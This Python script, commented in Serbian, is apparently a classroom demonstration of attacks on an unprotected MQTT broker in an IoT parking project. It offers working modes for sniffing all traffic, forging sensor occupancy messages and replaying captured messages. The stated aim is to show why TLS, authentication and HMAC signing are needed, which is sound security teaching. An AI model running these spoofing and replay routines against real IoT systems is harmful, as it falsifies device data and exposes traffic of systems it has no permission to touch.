"""Napad na IoT komunikaciju SmartPark-a (F3, korak 10 iz plana).

NAMENA: pokazati da se BEZ ZAŠTITE (faza A) poruke senzora mogu prisluškivati, lažirati i ponovo
slati, jer ih backend prima bez provere ko ih šalje. U fazi C se dodaju TLS, lozinke i HMAC potpis,
pa isti ovaj napad prestaje da radi. Skripta se pušta SAMO na vašem lokalnom brokeru, za demonstraciju.

Napadač ne mora da zna ništa o bazi ni da ima nalog - dovoljno je da se poveže na isti MQTT broker.

  python napad.py njuskaj                           slušaj i ispisuj sav saobraćaj (dokaz da nije šifrovan)
  python napad.py lazno-slobodno <lotId> <spotId>   lažno "slobodno" za mesto (oslobađa zauzeto mesto)
  python napad.py lazno-zauzeto  <lotId> <spotId>   lažno "zauzeto" (pravi lažnu zauzetost/upozorenje)
  python napad.py ponovi                            uhvati jednu pravu poruku pa je ponovo pošalji (replay)

lotId i spotId napadač pročita baš iz njuškanja: vide se u temi smartpark/{lotId}/spots/{spotId}/occupancy.
"""
import json
import os
import sys
import time

import paho.mqtt.client as mqtt

# isti nazivi kao kod simulatora, da u docker compose-u oba gadjaju istog brokera
MQTT_HOST = os.getenv("SIM_MQTT_HOST", "localhost")
MQTT_PORT = int(os.getenv("SIM_MQTT_PORT", "1883"))


def client(name):
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id=f"napadac-{name}")
    c.connect(MQTT_HOST, MQTT_PORT)
    return c


def forged(occupied, spot_id):
    """Lažna poruka senzora. ts i seq su proizvoljni, sig je prazan - u fazi A se ništa od toga ne proverava."""
    return json.dumps({
        "deviceId": f"senzor-{spot_id}",
        "type": "OCCUPANCY",
        "occupied": occupied,
        "ts": int(time.time() * 1000),
        "seq": 1,            # izmišljen redni broj
        "sig": "",           # bez potpisa
    })


def send_fake(occupied, lot_id, spot_id):
    topic = f"smartpark/{lot_id}/spots/{spot_id}/occupancy"
    payload = forged(occupied, spot_id)
    c = client("lazna")
    c.publish(topic, payload, qos=1).wait_for_publish(10)
    c.disconnect()
    print(f"Poslata lažna poruka na {topic}:\n  {payload}")
    print(f"\nBez zaštite backend ovo prihvata kao da dolazi od senzora mesta {spot_id} i menja mu stanje.")
    print("Proveri u aplikaciji (operater -> Mesta) ili u logu backenda.")


def sniff():
    print(f"Slušam sav saobraćaj na {MQTT_HOST}:{MQTT_PORT} (Ctrl+C za kraj)\n")
    c = client("njuskalo")

    def on_message(cl, userdata, msg):
        print(f"{time.strftime('%H:%M:%S')}  {msg.topic}\n            {msg.payload.decode('utf-8', 'replace')}")

    c.on_message = on_message
    c.subscribe("smartpark/#", qos=1)
    c.loop_forever()


def replay():
    """Uhvati jednu pravu poruku pa je POŠALJI PONOVO. Bez provere rednog broja backend je obradi drugi put."""
    print("Čekam jednu pravu poruku senzora da je snimim... (pusti simulator u drugom prozoru)")
    captured = {}
    c = client("replay")

    def on_message(cl, userdata, msg):
        if "/spots/" in msg.topic and not captured:
            captured["topic"] = msg.topic
            captured["payload"] = msg.payload
            cl.loop_stop()

    c.on_message = on_message
    c.subscribe("smartpark/+/spots/+/occupancy", qos=1)
    c.loop_start()
    while not captured:
        time.sleep(0.2)
    c.loop_stop()

    print(f"Snimljeno:\n  {captured['topic']}\n  {captured['payload'].decode()}")
    print("\nČekam 5 s pa šaljem istu poruku ponovo (ista ts i seq)...")
    time.sleep(5)
    c.publish(captured["topic"], captured["payload"], qos=1).wait_for_publish(10)
    c.disconnect()
    print("Poruka je poslata drugi put. Bez zaštite backend je ponovo obradi, iako je stara i već viđena.")


def main():
    args = sys.argv[1:]
    cmd = args[0] if args else ""
    try:
        if cmd == "njuskaj":
            sniff()
        elif cmd in ("lazno-slobodno", "lazno-zauzeto") and len(args) == 3:
            send_fake(cmd == "lazno-zauzeto", int(args[1]), int(args[2]))
        elif cmd == "ponovi":
            replay()
        else:
            print(__doc__)
            sys.exit(1)
    except KeyboardInterrupt:
        print("\nKraj.")
    except OSError as e:
        sys.exit(f"MQTT broker {MQTT_HOST}:{MQTT_PORT} nije dostupan ({e}). Pokreni ga sa docker compose up -d.")


if __name__ == "__main__":
    main()
